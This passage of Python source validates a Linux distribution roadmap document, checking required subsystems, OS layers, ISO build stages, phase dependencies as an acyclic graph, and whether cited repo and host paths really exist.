    adj: dict[str, list[str]] = {p["id"]: [] for p in phases}

    for p in phases:
        pid = p["id"]
        if p.get("has_invalid_dependencies"):
            errors.append(
                f"{pid}: invalid/unparseable dependency declaration '{p.get('invalid_dependencies_raw', '')}'"
            )
            continue
        for dep in p["dependencies"]:
            if dep not in id_set:
                errors.append(f"{pid} references undefined dependency '{dep}'")
                continue
            if dep == pid:
                errors.append(f"{pid} has self-dependency")
                continue
            adj[dep].append(pid)
            indegree[pid] += 1

    if errors:
        return [], errors

    q = deque(sorted(pid for pid, deg in indegree.items() if deg == 0))
    order: list[str] = []
    while q:
        node = q.popleft()
        order.append(node)
        for nxt in sorted(adj[node]):
            indegree[nxt] -= 1
            if indegree[nxt] == 0:
                q.append(nxt)

    if len(order) != len(id_set):
        cyclic = sorted(id_set - set(order))
        errors.append(f"Dependency cycle detected among phases: {cyclic}")
        return [], errors
    return order, []


_EXPLICIT_TARGET_MARKER_RE = re.compile(
    r"(?:\btarget\s*:|\bto-be-created\b|\bfuture\s*:|\b(?:future|planned|target)\s+(?:files?|paths?|artifacts?|deliverables?|packages?|stages?)\b)",
    re.IGNORECASE,
)

_TARGET_TABLE_COL_RE = re.compile(r"\bTarget\s+Whole-OS\s+State\b", re.IGNORECASE)
_TABLE_SEP_RE = re.compile(r"^\s*\|(?:\s*:?-{3,}:?\s*\|)+\s*$")

_TARGET_SECTION_RE = re.compile(
    r"^#{1,4}\s+.*\b(?:target\s+(?:architecture|layout|files|deliverables|artifacts|iso)|to-be-created|future\s+(?:files|artifacts|deliverables)|proposed\s+(?:files|deliverables))\b",
    re.IGNORECASE,
)


def _line_target_sections(text: str) -> dict[int, bool]:
    """Map 1-based line number -> whether the line falls under an explicit target/future section heading."""
    in_target = False
    mapping: dict[int, bool] = {}
    for lineno, line in enumerate(text.splitlines(), 1):
        if re.match(r"^#{1,4}\s+", line):
            in_target = bool(_TARGET_SECTION_RE.match(line))
        mapping[lineno] = in_target
    return mapping


def _line_target_table_columns(text: str) -> dict[int, set[int]]:
    """Map 1-based line number -> set of cell indices in markdown tables whose header matches Target Whole-OS State."""
    lines = text.splitlines()
    mapping: dict[int, set[int]] = {}
    active_cols: set[int] = set()
    i = 0
    while i < len(lines):
        line = lines[i]
        if (
            i + 1 < len(lines)
            and line.lstrip().startswith("|")
            and _TABLE_SEP_RE.match(lines[i + 1])
        ):
            active_cols = {
                idx
                for idx, (cell, _, _) in enumerate(_split_table_cells_with_spans(line))
                if _TARGET_TABLE_COL_RE.search(cell)
            }
            i += 2
            continue
        if line.lstrip().startswith("|") and active_cols:
            mapping[i + 1] = set(active_cols)
        elif not line.lstrip().startswith("|"):
            active_cols = set()
        i += 1
    return mapping


def validate_roadmap_rubric(
    repo_root: Path,
    *,
    check_live_host: bool = True,
    extra_host_allowlist: set[str] | None = None,
) -> ValidationResult:
    """Validate docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md against the full R2 engineering rubric."""
    roadmap = repo_root / "docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md"
    if not roadmap.is_file():
        return ValidationResult(False, ["Missing docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md"])
    text = roadmap.read_text(encoding="utf-8")
    if not text.strip():
        return ValidationResult(False, ["docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md is empty"])

    errors: list[str] = []
    low = text.lower()

    errors.extend(_find_placeholder_errors(text, "Roadmap"))

    # 1. All 21 repo subsystems (10 core pillars + 11 supporting modules)
    required_subsystems = (
        "voice",
        "control",
        "memory",
        "kernel",
        "harness",
        "shell",
        "widgets",
        "connectors",
        "department_agents",
        "skills",
        "skill_manifests",
        "filesystem",
        "learning",
        "youtube_brain",
        "display_server",
        "bin",
        "systemd",
        "scripts",
        "config",
        "contracts",
        "packaging",
    )
    for sub in required_subsystems:
        if not re.search(rf"(?:`{re.escape(sub)}/?`|\b{re.escape(sub)}/)", text):
            errors.append(f"Roadmap omits repo subsystem path token '{sub}/' or '`{sub}`'")

    # 2. All 11 Omarchy 4.5.0 OS integration layers
    omarchy_layers: list[tuple[str, tuple[str, ...]]] = [
        ("Layer 1: Kernel & /dev/jarvis ABI", ("/dev/jarvis", "jarvis.h", "99-jarvis.rules")),
        ("Layer 2: Bootloader, Initramfs & Splash", ("limine", "mkinitcpio", "plymouth")),
        ("Layer 3: Display Manager & Session Entry", ("sddm", "uwsm", "wayland-sessions")),
        ("Layer 4: OS Identity & Branding", ("os-release", "omarchy")),
        ("Layer 5: Compositor & Window Mgmt", ("hypr", "bootstrap.lua")),
        ("Layer 6: Desktop Shell, Bar, OSD & Launcher", ("quickshell", "shell.json")),
        ("Layer 7: Theming & Retinting", ("omarchy-theme-set", "themed", ".tpl")),
        ("Layer 8: Audio, Dictation & Voice", ("wireplumber", "voxtype", "superwhisper")),
        ("Layer 9: System/User Daemons & Self-Healing", ("systemd", "omarchy-healer")),
        ("Layer 10: Security, Policy, Firewall & Storage", ("ufw", "polkit", "snapper", "luks")),
        ("Layer 11: Updates, Migrations & Provisioning", ("omarchy-update", "omarchy-provision")),
    ]
    for layer_name, markers in omarchy_layers:
        if not any(m in low for m in markers):
            errors.append(f"Roadmap omits {layer_name} (expected one of {markers})")
        elif layer_name.startswith(("Layer 2", "Layer 8", "Layer 10")):
            # Ensure multi-component layers cover core keywords (not just 1 word)
            if layer_name.startswith("Layer 2") and not ("limine" in low and "mkinitcpio" in low and "plymouth" in low):
                errors.append("Roadmap Layer 2 must cover all three: limine, mkinitcpio, and plymouth")
            if layer_name.startswith("Layer 8") and not ("wireplumber" in low and ("voxtype" in low or "superwhisper" in low)):
                errors.append("Roadmap Layer 8 must cover wireplumber and dictation (voxtype or superwhisper)")
            if layer_name.startswith("Layer 10") and not (("polkit" in low) and ("snapper" in low or "luks" in low)):
                errors.append("Roadmap Layer 10 must cover polkit and storage/snapshot security (snapper/luks)")

    # 3. All 6 Standalone ISO pipeline stages
    iso_stages: list[tuple[str, tuple[str, ...]]] = [
        ("ISO Stage 1: archiso profile", ("archiso", "profiledef.sh", "airootfs")),
        ("ISO Stage 2: offline pacman mirror & Python wheelhouse/venv", ("omarchy-base.packages", "offline", "wheel")),
        ("ISO Stage 3: custom Arch packages", ("linux-jarvisos", "jarvis-os-")),
        ("ISO Stage 4: bare-metal Btrfs/LUKS2/Limine/Snapper installer", ("btrfs", "luks", "snapper")),
        ("ISO Stage 5: first-boot provisioning", ("omarchy-provision", "setup.py")),
        ("ISO Stage 6: CI/KVM OVMF validation", ("qemu", "ovmf")),
    ]
    for stage_name, markers in iso_stages:
        if not any(m in low for m in markers):
            errors.append(f"Roadmap omits {stage_name} (expected marker from {markers})")

    # 4. Concrete phases (>=5), dependencies, verification criteria, acyclic DAG
    phases = parse_roadmap_phases(text)
    if len(phases) < 5:
        errors.append(f"Roadmap defines only {len(phases)} phases; expected >= 5 concrete phases")
    for p in phases:
        if not p["has_dependencies_field"]:
            errors.append(f"{p['id']}: missing explicit 'Dependencies:' field")
        if not p["verification"]:
            errors.append(f"{p['id']}: missing explicit 'Verification Criteria:' / 'Exit Criteria:' field")

    topo_order, dag_errors = check_acyclic_dag(phases)
    errors.extend(dag_errors)

    # 5. Cross-reference to docs/ISSUE_INVENTORY.md
    if "ISSUE_INVENTORY.md" not in text:
        errors.append("Roadmap does not cross-reference docs/ISSUE_INVENTORY.md")

    target_sections = _line_target_sections(text)
    target_table_cols = _line_target_table_columns(text)

    def _is_exempt_segment(segment: str, lineno: int, *, allow_historical: bool = True, in_target_col: bool = False) -> bool:
        prose = re.sub(r"`[^`\n]+`", "``", segment)
        if target_sections.get(lineno, False) or in_target_col or _EXPLICIT_TARGET_MARKER_RE.search(prose):
            return True
        return bool(allow_historical and _HISTORICAL_LINE_RE.search(prose))

    def _is_exempt_rhs(rhs: str, lineno: int, *, in_target_col: bool = False) -> bool:
        rhs_prose = re.sub(r"`[^`\n]+`", " ", rhs)
        return (
            target_sections.get(lineno, False)
            or in_target_col
            or bool(_EXPLICIT_TARGET_MARKER_RE.search(rhs_prose))
            or bool(_RIGHT_REMOVED_RE.search(rhs_prose))
        )

    def _other_cell_has_historical(cells: list[tuple[str, int, int]], current_idx: int) -> bool:
        for idx, (c_text, _, _) in enumerate(cells):
            if idx == current_idx:
                continue
            if _HISTORICAL_LINE_RE.search(re.sub(r"`[^`\n]+`", "``", c_text)):
                return True
        return False

    def _split_prose_clauses(
        segment: str,
        *,
        split_top_level_delims: bool = False,
    ) -> list[tuple[str, int]]:
        """Split prose/table cells on sentence boundaries, `<br>`, and top-level `;`/` — `/` -- ` outside backticks."""
        masked = _mask_backticks_preserve_len(segment)
        sent_splits: list[tuple[int, int]] = []
        depth = 0
        i = 0
        n = len(masked)
        while i < n:
            ch = masked[i]
            if ch == "(":
                depth += 1
            elif ch == ")" and depth > 0:
                depth -= 1
            elif depth == 0:
                br_m = re.match(r"<br\s*/?>", masked[i:], re.IGNORECASE)
                if br_m:
                    sent_splits.append((i, i + len(br_m.group(0))))
                    i += len(br_m.group(0))
                    continue
                if ch in ".!?":
                    j = i + 1
                    if j + 1 < n and masked[j:j + 2] == "**":
                        j += 2
                    if j < n and segment[j] in (" ", "\t"):
                        k = j
                        while k < n and segment[k] in (" ", "\t"):
                            k += 1
                        if k < n:
                            before = masked[:i]
                            is_list_num = ch == "." and bool(
                                re.search(r"(?:^\s*|<br\s*/?>\s*|;\s*)\d+$", before, re.IGNORECASE)
                            )
                            is_abbrev = ch == "." and (
                                bool(re.search(r"(?:\b(?:e\.g|i\.e|vs|fig|no)|(?:^|\s)[A-Za-z])$", before, re.IGNORECASE))
                                or (
                                    bool(re.search(r"\betc$", before, re.IGNORECASE))
                                    and segment[k].islower()
                                )
                            )
                            if not is_list_num and not is_abbrev:
                                sent_splits.append((j, k))
                                i = k
                                continue
            i += 1

        sentences: list[tuple[str, int]] = []
        cur = 0
        for sep_start, sep_end in sent_splits:
            if sep_start > cur:
                sentences.append((segment[cur:sep_start], cur))
            cur = sep_end
        if cur < n:
            sentences.append((segment[cur:], cur))
        if not sentences:
            sentences = [(segment, 0)]

        path_hint_re = re.compile(r"`[^`\n]+`|\b(?:ui|configs)/|shell/drone/|omarchy-healer@\.service")
        final_clauses: list[tuple[str, int]] = []
        for s_text, s_off in sentences:
            if not (split_top_level_delims or _find_prose_arrows(s_text)):
                final_clauses.append((s_text, s_off))
                continue
            s_masked = _mask_backticks_preserve_len(s_text)
            split_points: list[tuple[int, int]] = []
            depth = 0
            idx = 0
            sn = len(s_masked)
            while idx < sn:
                ch = s_masked[idx]
                if ch == "(":
                    depth += 1
                elif ch == ")" and depth > 0:
                    depth -= 1
                elif depth == 0:
                    if ch == ";":
                        split_points.append((idx, idx + 1))
                    elif s_masked[idx:].startswith(" — "):
                        split_points.append((idx, idx + 3))
                        idx += 2
                    elif s_masked[idx:].startswith(" -- "):
                        split_points.append((idx, idx + 4))
                        idx += 3
                idx += 1
            if not split_points:
                final_clauses.append((s_text, s_off))
                continue
            sub_clauses: list[tuple[str, int]] = []
            scur = 0
            for sep_start, sep_end in split_points:
                sub_clauses.append((s_text[scur:sep_start], s_off + scur))
                scur = sep_end
            sub_clauses.append((s_text[scur:], s_off + scur))
            if any(path_hint_re.search(c) for c, _ in sub_clauses):
                final_clauses.extend((c, off) for c, off in sub_clauses if c)
            else:
                final_clauses.append((s_text, s_off))
        return final_clauses or [(segment, 0)]

    legacy_ref_clause_re = re.compile(
        r"^\s*`([^`:\n]+):\d+(?:-\d+)?`\s+(?:references|targets)\s+`([^`\n]+)`[.\s]*$",
        re.IGNORECASE,
    )
    these_target_re = re.compile(r"^\s*These\s+(?:are|remain|represent)\b", re.IGNORECASE)
    primary_deliverable_clause_re = re.compile(
        r"^\s*\*\*(?:Primary\s+areas|Target\s+deliverables)\s*:\*\*",
        re.IGNORECASE,
    )

    def _is_legacy_reference_clause(clause: str) -> bool:
        m = legacy_ref_clause_re.match(clause)
        if not m:
            return False
        src_rel = m.group(1).strip()
        target_rel = m.group(2).strip()
        return (repo_root / src_rel).exists() and any(target_rel.startswith(p) for p in _LEGACY_PREFIXES)

    def _is_clause_exempt(
        clauses: list[tuple[str, int]],
        clause_idx: int,
        clause: str,
        lineno: int,
        *,
        in_target_col: bool,
        is_table_row: bool,
    ) -> bool:
        if _is_exempt_segment(clause, lineno, allow_historical=True, in_target_col=in_target_col):
            return True
        if _is_legacy_reference_clause(clause):
            return True
        if (
            not is_table_row
            and primary_deliverable_clause_re.match(clause)
            and clause_idx + 1 < len(clauses)
        ):
            nxt_prose = re.sub(r"`[^`\n]+`", "``", clauses[clause_idx + 1][0])
            if these_target_re.match(nxt_prose) and _EXPLICIT_TARGET_MARKER_RE.search(nxt_prose):
                return True
        return False

    # 6. Current-state repo & host path traceability
    for lineno, line, rel, span_start, span_end in _extract_backticked_repo_paths_with_spans(text):
        is_table_row = line.lstrip().startswith("|")
        cells = _split_table_cells_with_spans(line)
        cell_idx = 0
        cell = line
        cell_start = 0
        if is_table_row:
            for idx, (part, start_col, end_col) in enumerate(cells):
                if span_start <= end_col:
                    cell_idx = idx
                    cell = part
                    cell_start = start_col
                    break
        cell_rel_start = span_start - cell_start
        cell_rel_end = span_end - cell_start
        clauses = _split_prose_clauses(cell, split_top_level_delims=is_table_row)
        clause = cell
        clause_start = 0
        clause_idx = 0
        for idx_c, (c_text, c_off) in enumerate(clauses):
            if c_off <= cell_rel_start and cell_rel_end <= c_off + len(c_text):
                clause = c_text
                clause_start = c_off
                clause_idx = idx_c
                break
        rel_start = cell_rel_start - clause_start
        rel_end = cell_rel_end - clause_start
        in_target_col = is_table_row and cell_idx in target_table_cols.get(lineno, ())
        arrows = _find_prose_arrows(clause)
        if arrows and rel_end <= arrows[0].start():
            exempt = _is_exempt_segment(clause[:arrows[0].start()], lineno, allow_historical=True, in_target_col=in_target_col) or (
                is_table_row and _other_cell_has_historical(cells, cell_idx)
            )
        elif arrows and rel_start >= arrows[0].end():
            seg_rhs = clause[arrows[-1].end():]
            for idx_a, a in enumerate(arrows):
                nxt_start = arrows[idx_a + 1].start() if idx_a + 1 < len(arrows) else len(clause)
                if rel_start >= a.end() and rel_end <= nxt_start:
                    seg_rhs = clause[a.end():nxt_start]
                    break
            exempt = _is_exempt_rhs(seg_rhs, lineno, in_target_col=in_target_col)
        else:
            exempt = _is_clause_exempt(
                clauses,
                clause_idx,
                clause,
                lineno,
                in_target_col=in_target_col,
                is_table_row=is_table_row,
            )
        if not exempt and not (repo_root / rel).exists():
            errors.append(f"docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md:{lineno}: fabricated/nonexistent current repo path `{rel}`")

    # Check explicitly known hallucinated current-state paths (including ANY ui/<path>)
    def _check_hallucinated_segment(seg: str, lineno: int) -> None:
        ui_match = re.search(r"\bui/[A-Za-z0-9_./-]+", seg)
        if ui_match:
            errors.append(f"docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md:{lineno}: hallucinated current-state path `{ui_match.group(0)}`")
        for bad in ("shell/drone/", "omarchy-healer@.service", "configs/"):
            if bad in seg:
                errors.append(f"docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md:{lineno}: hallucinated current-state path `{bad}`")

    for lineno, line in enumerate(text.splitlines(), 1):
        is_table_row = line.lstrip().startswith("|")
        cells = _split_table_cells_with_spans(line)
        for cell_idx, (cell, _, _) in enumerate(cells):
            in_target_col = is_table_row and cell_idx in target_table_cols.get(lineno, ())
            clauses = _split_prose_clauses(cell, split_top_level_delims=is_table_row)
            for clause_idx, (clause, _) in enumerate(clauses):
                arrows = _find_prose_arrows(clause)
                if arrows:
                    lhs = clause[:arrows[0].start()]
                    lhs_exempt = _is_exempt_segment(lhs, lineno, allow_historical=True, in_target_col=in_target_col) or (
                        is_table_row and _other_cell_has_historical(cells, cell_idx)
                    )
                    if not lhs_exempt:
                        _check_hallucinated_segment(lhs, lineno)
                    for idx_a, a in enumerate(arrows):
                        nxt_start = arrows[idx_a + 1].start() if idx_a + 1 < len(arrows) else len(clause)
                        rhs = clause[a.end():nxt_start]
                        if not _is_exempt_rhs(rhs, lineno, in_target_col=in_target_col):
                            _check_hallucinated_segment(rhs, lineno)
                else:
                    if not _is_clause_exempt(
                        clauses,
                        clause_idx,
                        clause,
                        lineno,
                        in_target_col=in_target_col,
                        is_table_row=is_table_row,
                    ):
                        _check_hallucinated_segment(clause, lineno)

    # Check host Omarchy/kernel path citations when cited as current authority
    host_allow = set(VERIFIED_HOST_AUTHORITIES)
    if extra_host_allowlist:
        host_allow |= extra_host_allowlist
    host_path_re = re.compile(
        r"`(/(?:usr/share/omarchy|usr/lib/modules/7\.3\.7-3-jarvisos1\.0|etc/(?:default/limine|mkinitcpio\.conf|plymouth|sddm\.conf\.d|os-release|udev/rules\.d|systemd/system/omarchy)|sys/class/misc/jarvis)[^`\s]*)`"
    )

    def _check_host_paths_segment(seg: str, lineno: int) -> None:
        for m in host_path_re.finditer(seg):
            hpath = m.group(1).rstrip("/")
            if any(ch in hpath for ch in ("*", "{", "}", "<", ">")):
                continue
            if check_live_host:
                try:
                    Path(hpath).stat()
                    exists_live = True
                except PermissionError:
                    exists_live = (
                        hpath in host_allow
                        or any(hpath == p or hpath.startswith(p + "/") for p in _ROOT_RESTRICTED_HOST_PREFIXES)
                    )
                except OSError:
                    exists_live = False
                if not exists_live and not (extra_host_allowlist and hpath in extra_host_allowlist):
                    errors.append(f"docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md:{lineno}: unverified host path `{hpath}`")
            else:
                in_allowlist = (
                    hpath in host_allow
                    or any(hpath.startswith(prefix) for prefix in _SCOPED_HOST_LEAF_DIRS)
                )
                if not in_allowlist:
                    errors.append(f"docs/OMARCHY_TO_JARVIS_ISO_ROADMAP.md:{lineno}: host path not in verified allowlist `{hpath}`")

    for lineno, line in enumerate(text.splitlines(), 1):
        is_table_row = line.lstrip().startswith("|")
        cells = _split_table_cells_with_spans(line)
        for cell_idx, (cell, _, _) in enumerate(cells):
            in_target_col = is_table_row and cell_idx in target_table_cols.get(lineno, ())
            clauses = _split_prose_clauses(cell, split_top_level_delims=is_table_row)
            for clause_idx, (clause, _) in enumerate(clauses):
                arrows = _find_prose_arrows(clause)
                if arrows:
                    lhs = clause[:arrows[0].start()]
                    lhs_exempt = _is_exempt_segment(lhs, lineno, allow_historical=True, in_target_col=in_target_col) or (
                        is_table_row and _other_cell_has_historical(cells, cell_idx)
                    )
                    if not lhs_exempt:
                        _check_host_paths_segment(lhs, lineno)
                    for idx_a, a in enumerate(arrows):
                        nxt_start = arrows[idx_a + 1].start() if idx_a + 1 < len(arrows) else len(clause)
                        rhs = clause[a.end():nxt_start]
                        if not _is_exempt_rhs(rhs, lineno, in_target_col=in_target_col):
                            _check_host_paths_segment(rhs, lineno)
                else:
                    if not _is_clause_exempt(
                        clauses,
                        clause_idx,
                        clause,
                        lineno,
                        in_target_col=in_target_col,
                        is_table_row=is_table_row,
                    ):
                        _check_host_paths_segment(clause, lineno)

    return ValidationResult(
        not errors,
        errors,
        {"phase_count": len(phases), "topological_order": topo_order},
    )
